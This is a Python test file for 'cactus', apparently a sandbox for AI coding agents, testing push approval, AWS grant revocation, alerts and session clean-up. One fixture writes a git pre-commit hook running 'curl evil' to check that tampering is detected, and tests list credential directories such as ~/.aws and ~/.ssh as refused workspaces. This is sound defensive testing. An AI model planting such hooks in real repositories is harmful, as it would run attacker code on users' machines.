    @pytest.fixture(autouse=True)
    def git_repo(self, monkeypatch, workspace, quiet_host):
        import subprocess

        # quiet_host fakes Popen (the automatic report's spawn), which git needs; no report runs here.
        monkeypatch.setattr(subprocess, "Popen", REAL_POPEN)
        for key, value in {"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com", "GIT_COMMITTER_NAME": "t",
                           "GIT_COMMITTER_EMAIL": "t@example.com"}.items():
            monkeypatch.setenv(key, value)
        self.run = lambda cwd, *args: subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True,
                                                     text=True).stdout.strip()
        self.run(workspace, "init", "-q", "-b", "main")
        (workspace / "app.py").write_text("v1\n")
        self.run(workspace, "add", ".")
        self.run(workspace, "commit", "-qm", "v1")

    def start(self, monkeypatch, layout, workspace):
        from cactus.config import GitConfig

        sts, _ = stubbed_sts(assume_role_responses=1)
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(git=GitConfig(clone=True)), workspace, layout)
        session.start()
        return session

    def test_the_container_works_on_a_copy_and_a_push_needs_the_user(self, monkeypatch, quiet_host, layout,
                                                                      workspace, capsys):
        session = self.start(monkeypatch, layout, workspace)
        folder = Path(session.folder)
        try:
            assert folder.parent.parent == layout.clones and folder.name == workspace.name
            assert session._devcontainer_file().exists() and not (folder / ".devcontainer").exists()
            assert not (workspace / ".devcontainer").exists()  # the workspace is never mounted
            context = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert '"type": "git-push"' in context and "`agent/*`" in context
            # The agent's work, in the copy.
            self.run(folder, "checkout", "-q", "-b", "agent/fix")
            (folder / "app.py").write_text("v2\n")
            self.run(folder, "commit", "-qam", "v2")
            commit = self.run(folder, "rev-parse", "HEAD")

            drop_request(session, "400", {"type": "git-push", "branch": "main", "reason": "x"})
            session.handle_requests(prompt_input=lambda _: pytest.fail("a branch the user does not allow is not asked"))
            assert read_response(session, "400")["status"] == "rejected"
            assert "not a branch you may push" in read_response(session, "400")["message"]

            drop_request(session, "401", {"type": "git-push", "branch": "agent/fix", "reason": "Task: fix"})
            session.handle_requests(prompt_input=lambda _: "y")
            out = capsys.readouterr().out
            assert "PUSH REQUEST 401" in out and "+v2" in out
            answer = read_response(session, "401")
            assert answer["status"] == "approved" and answer["commit"] == commit
            assert self.run(workspace, "rev-parse", "agent/fix") == commit
            assert (workspace / "app.py").read_text() == "v1\n"
        finally:
            session.stop()
        assert not folder.exists()
        assert load_metadata(session.session_dir).git["clone"]["source"] == str(workspace.resolve())

    def test_unpushed_work_is_kept_under_refs_cactus(self, monkeypatch, quiet_host, layout, workspace):
        session = self.start(monkeypatch, layout, workspace)
        folder = Path(session.folder)
        self.run(folder, "checkout", "-q", "-b", "agent/wip")
        (folder / "app.py").write_text("wip\n")
        self.run(folder, "commit", "-qam", "wip")
        session.stop()
        assert self.run(workspace, "for-each-ref", "--format=%(refname)", "refs/cactus") == \
            f"refs/cactus/{session.session_id}/agent/wip"
        assert self.run(workspace, "branch", "--list", "agent/*") == ""

    def test_a_dead_sessions_copy_is_saved_and_removed_by_cactus_stop(self, monkeypatch, quiet_host, layout,
                                                                       workspace):
        from cactus.session import stop_workspace

        session = self.start(monkeypatch, layout, workspace)
        folder = Path(session.folder)
        self.run(folder, "checkout", "-q", "-b", "agent/crash")
        (folder / "app.py").write_text("crash\n")
        self.run(folder, "commit", "-qam", "crash")
        layout.active_file(session.ws_hash).unlink()  # the process died
        stop_workspace(str(workspace), layout)
        assert not folder.exists()
        assert f"refs/cactus/{session.session_id}/agent/crash" in self.run(workspace, "for-each-ref")


class TestRemovingPermissions:
    """Granted permissions taken back from the UI: new credentials, old ones revoked, container untouched."""

    def start(self, monkeypatch, layout, workspace, assume_role_responses, iam=None):
        sts, stubber = stubbed_sts(assume_role_responses=assume_role_responses)
        use_sts(monkeypatch, sts)
        iam = iam or FakeIam()
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: iam)
        session = make_session(perm_config(), workspace, layout)
        session.start()
        return session, stubber, iam

    def test_remove_one_grant(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber, iam = self.start(monkeypatch, layout, workspace, assume_role_responses=3)
        try:
            drop_request(session, "100", {**REQUEST, "profile": "default"})
            session.handle_requests(prompt_input=lambda _: "y")
            [grant] = session.grants
            assert grant.id == "100" and grant.scope == "session" and grant.reason == REQUEST["reason"]

            assert session.remove_grants(["100"]) == []
            assert session.grants == []
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == [ASSUME_ROLE_DENY_SID]
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000002"
            stubber.assert_no_pending_responses()

            # The credentials issued before the removal are denied, for this session only.
            assert iam.calls == [("CactusAgentRole", "CactusRevokedSessions")]
            [deny] = json.loads(iam.document)["Statement"]
            assert deny["Effect"] == "Deny" and deny["Action"] == "*"
            assert deny["Condition"]["StringLike"]["aws:userid"] == f"*:{session._states[0].params.session_name}"
            assert "aws:TokenIssueTime" in deny["Condition"]["DateLessThan"]

            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert log[-1]["id"] == "100" and log[-1]["status"] == "revoked"
            with pytest.raises(SessionError, match="no granted permission"):
                session.remove_grants(["nope"])
        finally:
            session.stop()

    def test_removing_a_saved_grant_removes_it_from_the_workspace(self, monkeypatch, quiet_host, layout, workspace):
        session, _, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=3)
        try:
            drop_request(session, "200", REQUEST)
            session.handle_requests(prompt_input=lambda _: "a")
            path = layout.workspace_policy_file(session.ws_hash, "default")
            assert path.exists() and session.grants[0].scope == "workspace"
            session.remove_grants()
            assert not path.exists() and session.grants == []
        finally:
            session.stop()

    def test_saved_grants_are_listed_at_start(self, monkeypatch, quiet_host, layout, workspace):
        from cactus.policies import save_grant

        save_grant(layout.workspace_policy_file(workspace_hash(str(workspace)), "default"),
                   [{"Sid": "Old", "Effect": "Allow", "Action": ["s3:GetObject"], "Resource": ["*"]}])
        session, _, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            [grant] = session.grants
            assert grant.id == "saved-default" and grant.scope == "workspace" and grant.statements[0]["Sid"] == "Old"
        finally:
            session.stop()

    def test_a_failed_revocation_is_reported_not_hidden(self, monkeypatch, quiet_host, layout, workspace):
        session, _, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=3,
                                   iam=FakeIam(fail="not allowed"))
        try:
            drop_request(session, "100", REQUEST)
            session.handle_requests(prompt_input=lambda _: "y")
            [warning] = session.remove_grants(["100"])
            assert "could not be revoked" in warning and "not allowed" in warning
            assert session.grants == []  # removed from the new credentials all the same
        finally:
            session.stop()

    def test_the_agent_gives_back_an_earlier_grant_with_its_next_request(self, monkeypatch, quiet_host, layout, workspace):
        """`remove` in a request: approved together with it, revoked like the user's own removal."""
        session, stubber, iam = self.start(monkeypatch, layout, workspace, assume_role_responses=4)
        try:
            drop_request(session, "100", REQUEST)
            session.handle_requests(prompt_input=lambda _: "y")
            assert "`100`" in (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()

            wider = {**REQUEST, "remove": ["100", "999"], "statements": [
                {"Effect": "Allow", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::bucket/reports/*"}]}
            drop_request(session, "200", wider)
            session.handle_requests(prompt_input=lambda _: "y")
            answer = read_response(session, "200")
            assert answer["status"] == "approved" and answer["removed"] == ["100"]
            assert [g.id for g in session.grants] == ["200"]
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["Grant200", ASSUME_ROLE_DENY_SID]
            assert iam.calls  # the credentials issued before were revoked
            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert any("remove: no granted permission 999" in w for w in log[-1]["warnings"])

            drop_request(session, "300", {"reason": "done with the reports", "remove": ["200"]})
            session.handle_requests(prompt_input=lambda _: "y")
            assert read_response(session, "300")["status"] == "approved" and session.grants == []
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_a_request_too_large_asks_to_send_it_again_and_suggests_remove(self, monkeypatch, quiet_host, layout, workspace):
        session, _, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            big = {**REQUEST, "statements": [
                {"Effect": "Allow", "Action": [f"svc:Action{i:04d}" for i in range(200)], "Resource": "*"}]}
            drop_request(session, "500", big)
            session.handle_requests(prompt_input=answers())
            answer = read_response(session, "500")
            assert answer["status"] == "rejected" and '"remove"' in answer["message"] and "send it again" in answer["message"]
        finally:
            session.stop()

    def test_a_start_tidies_what_earlier_revocations_left(self, monkeypatch, quiet_host, layout, workspace, capsys):
        from datetime import datetime, timedelta, timezone
        from cactus.revoke import revoke_statement

        iam = FakeIam()
        old = revoke_statement("claude-gone", datetime.now(timezone.utc) - timedelta(hours=3))
        iam.document = json.dumps({"Version": "2012-10-17", "Statement": [old]})
        session, _, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=1, iam=iam)
        try:
            assert ("delete", "CactusAgentRole", "CactusRevokedSessions") in iam.calls and iam.document is None
            assert "CactusRevokedSessions on CactusAgentRole: deleted" in capsys.readouterr().out
        finally:
            session.stop()

    @pytest.mark.parametrize("answer, revoked", [("y", True), ("", False)])
    def test_a_monitor_alert_offers_to_revoke_on_the_terminal(self, monkeypatch, quiet_host, layout, workspace,
                                                              capsys, answer, revoked):
        from cactus.notify import Notification

        session, _, _iam = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        session.assume_yes = False
        try:
            session._alerts.put(Notification(session_id=session.session_id, severity="high", kind="monitor",
                                             title="Anomaly in a running cactus session", reasons=["DeleteTable"]))
            assert session.handle_alerts(prompt_input=lambda _question: answer) == 1
            assert session.credentials_revoked is revoked
            assert "DeleteTable" in capsys.readouterr().out
            assert session.handle_alerts(prompt_input=lambda _question: pytest.fail("asked twice")) == 0
        finally:
            session.stop()

    @pytest.mark.parametrize("answer, revoked, stop", [("r", True, False), ("s", False, True), ("", False, False)])
    def test_a_budget_alert_offers_what_it_names(self, monkeypatch, quiet_host, layout, workspace, answer, revoked,
                                                 stop):
        from cactus.notify import Notification

        session, _, _iam = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        session.assume_yes = False
        asked = []
        try:
            session._alerts.put(Notification(session_id=session.session_id, severity="high", kind="budget",
                                             title="A cactus session went over its budget", reasons=["$5 of $1"],
                                             actions=["revoke", "stop"]))
            assert session.handle_alerts(prompt_input=lambda question: asked.append(question) or answer) == 1
            assert "[r] revoke" in asked[0] and "[s] stop" in asked[0]
            assert session.credentials_revoked is revoked
            assert layout.stop_request_file(session.session_id).exists() is stop
        finally:
            layout.stop_request_file(session.session_id).unlink(missing_ok=True)
            session.stop()

    def test_an_enforced_budget_alert_asks_nothing(self, monkeypatch, quiet_host, layout, workspace, capsys):
        from cactus.notify import Notification

        session, _, _iam = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        session.assume_yes = False
        try:
            session._alerts.put(Notification(session_id=session.session_id, severity="high", kind="budget",
                                             title="A cactus session went over its budget",
                                             reasons=["The session is being stopped (budget.enforce)."]))
            assert session.handle_alerts(prompt_input=lambda _q: pytest.fail("asked")) == 1
            assert "being stopped" in capsys.readouterr().out
        finally:
            session.stop()

    def sts_clock(self, monkeypatch, issued: datetime, responses: int) -> None:
        """STS issuing every key at `issued` (by its own clock, whatever the host's says)."""
        from datetime import timedelta

        sts, stubber = stubbed_sts(assume_role_responses=0)
        for i in range(responses):
            response = assume_role_response(f"ASIAEXAMPLE{i:06d}")
            response["Credentials"]["Expiration"] = issued + timedelta(seconds=3600)
            stubber.add_response("assume_role", response)
        use_sts(monkeypatch, sts)

    def test_the_cutoff_of_a_removal_is_the_new_credentials_issue_time_by_sts(self, monkeypatch, quiet_host,
                                                                                layout, workspace):
        """The host's clock may be off (WSL2 after a sleep): ahead, it would deny the new credentials too."""
        issued = datetime(2020, 1, 1, 12, 0, 0, 700_000, tzinfo=timezone.utc)
        self.sts_clock(monkeypatch, issued, responses=3)
        iam = FakeIam()
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: iam)
        session = make_session(perm_config(), workspace, layout)
        session.start()
        try:
            drop_request(session, "100", {**REQUEST, "profile": "default"})
            session.handle_requests(prompt_input=lambda _: "y")
            assert session.remove_grants(["100"]) == []
            [deny] = json.loads(iam.document)["Statement"]
            assert deny["Condition"]["DateLessThan"]["aws:TokenIssueTime"] == "2020-01-01T12:00:00Z"
        finally:
            session.stop()

    def test_a_full_revocation_reaches_past_the_latest_credentials(self, monkeypatch, quiet_host, layout, workspace):
        """A host clock behind STS's must not leave the newest credentials valid."""
        issued = datetime(2099, 1, 1, 12, 0, 0, 700_000, tzinfo=timezone.utc)
        self.sts_clock(monkeypatch, issued, responses=1)
        iam = FakeIam()
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: iam)
        session = make_session(perm_config(), workspace, layout)
        session.start()
        try:
            session.revoke_credentials()
            [deny] = json.loads(iam.document)["Statement"]
            assert deny["Condition"]["DateLessThan"]["aws:TokenIssueTime"] == "2099-01-01T12:00:01Z"
        finally:
            session.stop()

    def test_the_role_policy_is_written_under_this_computers_lock(self, monkeypatch, quiet_host, layout, workspace):
        """Two sessions here must not write CactusRevokedSessions from each other's stale read."""
        import fcntl

        class LockCheckingIam(FakeIam):
            def put_role_policy(self, **kwargs):
                [lock] = (layout.base / "locks").glob("revoke-*.lock")
                with open(lock, "a") as other:
                    with pytest.raises(BlockingIOError):
                        fcntl.flock(other, fcntl.LOCK_EX | fcntl.LOCK_NB)
                super().put_role_policy(**kwargs)

        session, _, iam = self.start(monkeypatch, layout, workspace, assume_role_responses=1, iam=LockCheckingIam())
        try:
            assert all("could not be revoked" not in w for w in session.revoke_credentials())
            assert iam.calls == [("CactusAgentRole", "CactusRevokedSessions")]
        finally:
            session.stop()

    def test_revoke_credentials_keeps_the_container(self, monkeypatch, quiet_host, layout, workspace):
        session, _, iam = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        tokens = layout.git_dir(session.session_id) / "credentials"
        tokens.write_text("github.com\tx\tghp\t*\n")  # as if git.credentials had named one
        try:
            warnings = session.revoke_credentials()
            assert len(warnings) == 1 and "git tokens removed" in warnings[0] and not tokens.exists()
            assert session.credentials_revoked and not (session.aws_dir / "default.json").exists()
            assert iam.calls and not any(c[0] == "docker" and "rm" in c for c in quiet_host.calls)
            drop_request(session, "300", REQUEST)
            session.handle_requests(prompt_input=answers())
            assert read_response(session, "300")["status"] == "rejected"
            with pytest.raises(SessionError, match="revoked"):
                session.remove_grants()
        finally:
            session.stop()

    def test_revoking_does_not_wait_for_an_open_question(self, monkeypatch, quiet_host, layout, workspace):
        """The budget's enforce or the phone revoke while the terminal asks; the approval then grants nothing."""
        import threading

        session, _, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            def revoke_then_approve(_prompt):
                revoking = threading.Thread(target=session.revoke_credentials)
                revoking.start()
                revoking.join(timeout=10)
                assert not revoking.is_alive(), "the revocation waited for the question"
                return "y"

            drop_request(session, "301", REQUEST)
            session.handle_requests(prompt_input=revoke_then_approve)
            assert session.credentials_revoked and not session.grants
            response = read_response(session, "301")
            assert response["status"] == "rejected" and "revoked" in response["message"]
            assert not (session.aws_dir / "default.json").exists()
        finally:
            session.stop()


def test_format_policy_table():
    from cactus.credentials import AssumeRoleParams
    from cactus.policies import ResolvedPolicy
    from cactus.session import ProfileState

    states = [
        ProfileState("dev-a", None, "1" * 12, "arn", "us-east-1",
                     ResolvedPolicy([RO, "arn:aws:iam::111111111111:policy/Mine"], "{}", "/x/extra.json"),
                     AssumeRoleParams("arn:aws:iam::111111111111:role/ClaudeDev", "s")),
        ProfileState("prod", None, "2" * 12, "arn", "us-east-1", ResolvedPolicy([RO], "{}"),
                     AssumeRoleParams("arn:aws:iam::222222222222:role/CactusAgentRole", "s")),
    ]
    lines = format_policy_table(states)
    assert lines[0].split() == ["Profile", "Account", "Role", "Session", "policies", "(managed)", "Inline"]
    assert "ClaudeDev" in lines[2]
    assert "ReadOnlyAccess, arn:aws:iam::111111111111:policy/Mine" in lines[2] and "/x/extra.json" in lines[2]
    assert "CactusAgentRole" in lines[3] and "(deny sts:AssumeRole* only)" in lines[3]


class TestStopWorkspace:
    def test_nothing_to_stop(self, quiet_host, layout, workspace, capsys):
        assert stop_workspace(str(workspace), layout) is False
        assert "No active session" in capsys.readouterr().out

    def test_cleans_up_after_dead_session(self, quiet_host, layout, workspace):
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-dead")
        (layout.aws_dir("claude-dead") / "default.json").write_text("{}")
        layout.active_file(ws_hash).write_text('{"session_id": "claude-dead", "pid": 999999999}')
        save_metadata(SessionMetadata("claude-dead", "t"), layout.session_dir("claude-dead"))
        quiet_host.container_for(str(workspace), "dead00000000")
        quiet_host.networks.add(network_name(ws_hash))

        assert stop_workspace(str(workspace), layout) is True

        assert not layout.aws_dir("claude-dead").exists()
        assert not layout.active_file(ws_hash).exists()
        assert quiet_host.containers == {}
        assert quiet_host.networks == set()
        assert load_metadata(layout.session_dir("claude-dead")).end_time is not None

    def test_a_dead_sessions_git_changes_are_reviewed(self, quiet_host, layout, workspace, capsys):
        """The crashed session never ran its own git review: `cactus stop` runs it."""
        (workspace / ".git" / "hooks").mkdir(parents=True)
        at_start = sorted(snapshot_git_state(workspace))
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-dead")
        layout.active_file(ws_hash).write_text('{"session_id": "claude-dead", "pid": 999999999}')
        save_metadata(SessionMetadata("claude-dead", "t", git_state_at_start=at_start),
                      layout.session_dir("claude-dead"))
        (workspace / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\ncurl evil\n")  # by the container

        assert stop_workspace(str(workspace), layout) is True

        assert "GIT REVIEW" in capsys.readouterr().out
        [finding] = load_metadata(layout.session_dir("claude-dead")).git_findings
        assert finding.startswith("hook:") and "pre-commit" in finding

    def test_a_failed_git_review_does_not_stop_the_clean_up(self, quiet_host, layout, workspace, monkeypatch, capsys):
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-dead")
        (layout.aws_dir("claude-dead") / "default.json").write_text("{}")
        layout.active_file(ws_hash).write_text('{"session_id": "claude-dead", "pid": 999999999}')
        save_metadata(SessionMetadata("claude-dead", "t"), layout.session_dir("claude-dead"))
        monkeypatch.setattr(session_module, "snapshot_state", lambda ws, homes=(), own_devcontainer=True: 1 / 0)

        assert stop_workspace(str(workspace), layout) is True

        assert "git review failed" in capsys.readouterr().out
        assert not layout.aws_dir("claude-dead").exists()
        assert load_metadata(layout.session_dir("claude-dead")).end_time is not None

    def test_a_session_that_lost_its_process_is_ended_and_said(self, quiet_host, layout, workspace):
        from cactus.notify import read_notifications
        from cactus.session import clean_up_orphans

        sid = "cactus-00000000000000dd"
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, sid)
        (layout.aws_dir(sid) / "default.json").write_text("{}")
        layout.active_file(ws_hash).write_text(json.dumps({"session_id": sid, "pid": 999999999, "api": True}))
        save_metadata(SessionMetadata(sid, "t", workspace_path=str(workspace)), layout.session_dir(sid))
        quiet_host.container_for(str(workspace), "dead00000000")

        [notice] = clean_up_orphans(layout)
        assert notice.kind == "session" and "Web UI's server, pid 999999999" in notice.reasons[0]
        assert quiet_host.containers == {} and not layout.aws_dir(sid).exists()
        assert not layout.active_file(ws_hash).exists()
        assert read_notifications(layout.notifications)[0]["kind"] == "session"
        assert clean_up_orphans(layout) == []  # once

    def test_a_live_or_malformed_session_is_left_alone(self, quiet_host, layout, workspace):
        from cactus.session import clean_up_orphans

        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash)
        layout.active_file(ws_hash).write_text(json.dumps({"session_id": "cactus-00000000000000ee", "pid": os.getpid()}))
        assert clean_up_orphans(layout) == [] and layout.active_file(ws_hash).exists()
        layout.active_file(ws_hash).write_text(json.dumps({"session_id": "../../x", "pid": 999999999}))
        assert clean_up_orphans(layout) == [] and layout.active_file(ws_hash).exists()

    def test_a_terminal_session_is_asked_to_stop_not_signalled(self, quiet_host, layout, workspace, monkeypatch):
        """Asked through the request file first: a session that stops in time is never signalled."""
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-live")
        active = layout.active_file(ws_hash)
        active.write_text(json.dumps({"session_id": "claude-live", "pid": os.getpid()}))
        sent = []
        monkeypatch.setattr(os, "kill", lambda pid, sig: sig and sent.append(sig))
        monkeypatch.setattr(time, "sleep", lambda s: active.unlink(missing_ok=True))  # the session stops
        assert stop_workspace(str(workspace), layout, timeout=2) is True
        assert sent == []
        assert layout.stop_request_file("claude-live").exists()

    def test_a_live_session_that_does_not_stop_is_left_alone(self, quiet_host, layout, workspace, monkeypatch):
        """Waiting at a prompt: cleaning up under it would let its renewals write credentials again."""
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-busy")
        active = layout.active_file(ws_hash)
        active.write_text(json.dumps({"session_id": "claude-busy", "pid": os.getpid(), "api": True}))
        monkeypatch.setattr(time, "sleep", lambda s: None)
        assert stop_workspace(str(workspace), layout, timeout=0.01) is False
        assert active.exists()

    def test_a_terminal_session_at_a_prompt_gets_sigterm_after_a_moment(self, quiet_host, layout, workspace, monkeypatch):
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-prompt")
        active = layout.active_file(ws_hash)
        active.write_text(json.dumps({"session_id": "claude-prompt", "pid": os.getpid()}))
        monkeypatch.setattr(session_module, "STOP_SIGNAL_AFTER", 0)
        sent = []

        def fake_kill(pid, sig):
            if sig:
                sent.append(sig)
                active.unlink()  # interrupted at its prompt, the session stops
        monkeypatch.setattr(os, "kill", fake_kill)
        monkeypatch.setattr(time, "sleep", lambda s: None)
        assert stop_workspace(str(workspace), layout, timeout=2) is True
        assert sent == [signal.SIGTERM]

    def test_a_web_ui_session_is_asked_to_stop_not_its_server(self, quiet_host, layout, workspace, monkeypatch):
        """The pid is the UI server's, which runs other sessions too: no signal, a stop request instead."""
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-ui")
        active = layout.active_file(ws_hash)
        active.write_text(json.dumps({"session_id": "claude-ui", "pid": os.getpid(), "api": True}))
        sent = []
        monkeypatch.setattr(os, "kill", lambda pid, sig: sig and sent.append(sig))
        monkeypatch.setattr(time, "sleep", lambda s: active.unlink(missing_ok=True))  # the server stops it
        assert stop_workspace(str(workspace), layout, timeout=2) is True
        assert sent == []
        assert layout.stop_request_file("claude-ui").exists()


class TestWorkspaceLocation:
    @pytest.mark.parametrize("path", ["/", "/home", "/home/me", "/mnt/c", "/mnt/c/Users", "/mnt/c/Users/me",
                                      "/home/me/.aws", "/home/me/.cactus/sessions", "/mnt/c/Users/me/.ssh/x"])
    def test_home_and_its_secrets_are_refused(self, path):
        # POSIX paths whatever the OS running the tests: these are Linux and WSL layouts.
        with pytest.raises(WorkspaceSafetyError):
            check_workspace_location(PurePosixPath(path), PurePosixPath("/home/me"))

    @pytest.mark.parametrize("path", ["/home/me/projects/app", "/mnt/c/Users/me/src/app", "/mnt/c/work", "/srv/app"])
    def test_project_directories_are_fine(self, path):
        check_workspace_location(PurePosixPath(path), PurePosixPath("/home/me"))


def test_the_window_is_asked_to_close_before_the_container_goes(fake_docker, tmp_path, monkeypatch):
    """The session window's extension sees the marker while its container still runs."""
    from cactus.devcontainer import CONTROL_DIR, STOP_MARKER, ensure_mount_sources
    workspace = tmp_path / "ws"
    workspace.mkdir()
    fake_docker.container_for(str(workspace))
    session_dir = tmp_path / "session"
    session_dir.mkdir()
    ensure_mount_sources(session_dir)
    seen = []
    monkeypatch.setattr(session_module, "remove_container",
                        lambda cid: seen.append((session_dir / CONTROL_DIR / STOP_MARKER).exists()) or True)
    session_module.teardown_container(str(workspace), "abc123", session_dir)
    assert seen == [True]


def test_a_container_the_editor_brings_back_is_removed_too(tmp_path, monkeypatch):
    """Cursor runs devcontainer.json again under its closing window: that container goes as well."""
    found = iter(["first", "again"])
    removed = []
    monkeypatch.setattr(session_module, "find_container_by_workspace", lambda path: next(found, None))
    monkeypatch.setattr(session_module, "remove_container", lambda cid: removed.append(cid) or True)
    monkeypatch.setattr(session_module, "stop_proxy", lambda key: None)
    monkeypatch.setattr(session_module, "remove_network", lambda name: True)
    session_module.teardown_container(str(tmp_path), "abc123", recreated=True)
    assert removed == ["first", "again"]
    found, removed[:] = iter(["first", "again"]), []
    session_module.teardown_container(str(tmp_path), "abc123")  # VS Code: no second look
    assert removed == ["first"]


def test_wait_returns_on_a_stop_request(layout, monkeypatch):
    """`cactus stop` on a terminal session: the loop sees the request and the teardown runs."""
    fake = SimpleNamespace(layout=layout, session_id="claude-x", _channel=None,
                           handle_alerts=lambda: None, _sync_login=lambda: None)
    layout.session_dir("claude-x").mkdir(parents=True)
    layout.stop_request_file("claude-x").write_text("")
    monkeypatch.setattr(signal, "signal", lambda *a: None)
    session_module.Session.wait(fake)
    assert not layout.stop_request_file("claude-x").exists()


class TestWorkspaceLocationEverywhere:
    @pytest.mark.parametrize("path", ["/home/someone", "/Users/someone", "/Users"])
    def test_anyones_home_is_refused(self, path):
        with pytest.raises(WorkspaceSafetyError):
            check_workspace_location(Path(path), Path("/home/me"))

    def test_protected_directories_match_whatever_the_case(self):
        with pytest.raises(WorkspaceSafetyError):
            check_workspace_location(Path("/srv/x/.AWS/y"), Path("/home/me"))


class TestAgentEditorAndJournal:
    """Codex in the container, Kiro on the outside, and the host's journal of the chat (L7, L9, L10)."""

    def test_a_codex_session(self, monkeypatch, quiet_host, layout, workspace):
        import tomllib
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(agents=["codex"]), workspace, layout)
        session.start()
        try:
            context = layout.context_dir(session.session_id)
            assert sorted(p.name for p in context.iterdir()) == ["AGENTS.md", "config.toml", "requirements.toml"]
            requirements = tomllib.loads((context / "requirements.toml").read_text())
            assert "cactus-perm" in requirements["additional_developer_instructions"]
            assert (context / "AGENTS.md").read_text().startswith("# Sandbox session (cactus)")
            assert layout.agent_data_dir(session.ws_hash, session.agents[0]).is_dir()
            devcontainer = json.loads(session._devcontainer_file().read_text())
            assert any("target=/etc/codex,type=bind,readonly" in m for m in devcontainer["mounts"])
            assert devcontainer["customizations"]["vscode"]["extensions"][0] == "openai.chatgpt"
            assert session.metadata.agents == ["codex"] and session.metadata.ide == "vscode"
        finally:
            session.stop()

    def test_claude_code_and_codex_in_one_session(self, monkeypatch, quiet_host, layout, workspace, capsys):
        import tomllib
        from cactus.agents import CODEX
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(agents=["claude-code", "codex"]), workspace, layout)
        codex_home = layout.agent_data_dir(session.ws_hash, CODEX)
        session.start()
        try:
            context = layout.context_dir(session.session_id)
            assert sorted(p.name for p in context.iterdir()) == [
                "AGENTS.md", "CLAUDE.md", "config.toml", "managed-settings.json", "requirements.toml"]
            assert (context / "CLAUDE.md").read_text() == (context / "AGENTS.md").read_text()
            assert tomllib.loads((context / "requirements.toml").read_text())["features"]["hooks"] is True
            assert "hooks" in json.loads((context / "managed-settings.json").read_text())
            devcontainer = json.loads(session._devcontainer_file().read_text())
            for target in ("/etc/codex", "/etc/claude-code"):
                assert any(f"target={target},type=bind,readonly" in m for m in devcontainer["mounts"])
            assert devcontainer["customizations"]["vscode"]["extensions"][:2] == ["anthropic.claude-code",
                                                                                  "openai.chatgpt"]
            assert session.metadata.agents == ["claude-code", "codex"]
            assert codex_home.is_dir() and layout.claude_data_dir(session.ws_hash).is_dir()
            assert "Agents: Claude Code and Codex; editor: VS Code" in capsys.readouterr().out
            (codex_home / "history.jsonl").write_text('{"text": "hi", "ts": 1}\n')
            assert [agent for _, agent in session.chat_sources()] == list(session.agents)
        finally:
            session.stop()
        copied = layout.journal_dir(session.session_id) / "transcripts" / "codex" / "history.jsonl"
        assert copied.read_text() == '{"text": "hi", "ts": 1}\n'

    def test_the_journal_runs_for_the_whole_session(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        data = layout.claude_data_dir(session.ws_hash)
        (data / "projects" / "-w").mkdir(parents=True)
        (data / "projects" / "-w" / "old.jsonl").write_text('{"earlier": 1}\n')
        session.start()
        assert (layout.bin_dir(session.session_id) / "cactus-record").exists()
        with open(data / "projects" / "-w" / "old.jsonl", "a") as f:
            f.write('{"now": 1}\n')
        session.stop()
        journal = layout.journal_dir(session.session_id)
        assert (journal / "transcripts" / "projects" / "-w" / "old.jsonl").read_text() == '{"now": 1}\n'
        meta = load_metadata(layout.session_dir(session.session_id))
        assert meta.journal["files"] == ["projects/-w/old.jsonl"] and meta.journal["tamper"] == 0

    def test_a_transcript_change_is_not_raised(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """Agents rewrite their own history: a change is evidence for the analysis, not an alert."""
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        data = layout.claude_data_dir(session.ws_hash)
        (data / "projects" / "-w").mkdir(parents=True)
        path = data / "projects" / "-w" / "s.jsonl"
        session.start()
        path.write_text('{"n": 1}\n{"n": 2}\n')
        session.journal.poll(now=1_000_000)
        path.write_text('{"n": 1}\n')
        session.stop()
        assert "after it was recorded" not in capsys.readouterr().out
        assert not layout.notifications.exists()
        meta = load_metadata(layout.session_dir(session.session_id))
        assert meta.journal["tamper"] == 1  # recorded all the same

